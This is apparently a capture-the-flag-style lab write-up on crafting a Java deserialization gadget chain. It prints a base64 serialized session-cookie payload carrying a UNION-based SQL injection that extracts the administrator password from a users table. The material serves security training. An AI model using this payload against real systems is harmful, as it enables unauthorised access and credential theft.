# Lab: Developing a custom gadget chain for Java deserialization
### Steps

1. Observe file `8-ProductTemplate.java` anc compare against `ProductTemplate.java` which is a version to be able to craft a gadget chain
2. `Main.java` uses a way to instantiate `ProductTemplate.java` in order to pass the payload, which is an `SQL` attack string
3. Run `Main.java`
```shell
$ javac Main.java
$ java Main.java
```
Example:
```shell
$ java Main.java 
Serialized object: rO0ABXNyACNkYXRhLnByb2R1Y3RjYXRhbG9nLlByb2R1Y3RUZW1wbGF0ZQAAAAAAAAABAgABTAACaWR0ABJMamF2YS9sYW5nL1N0cmluZzt4cHQAXycgVU5JT04gU0VMRUNUIE5VTEwsIE5VTEwsIE5VTEwsIENBU1QocGFzc3dvcmQgQVMgbnVtZXJpYyksIE5VTEwsIE5VTEwsIE5VTEwsIE5VTEwgRlJPTSB1c2Vycy0t
Deserialized object ID: ' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--
```
4. Use Serialized object to replace `Cookie: session=`
5. Output is an error indicating administrator password. Since application is vulnerable to SQL injection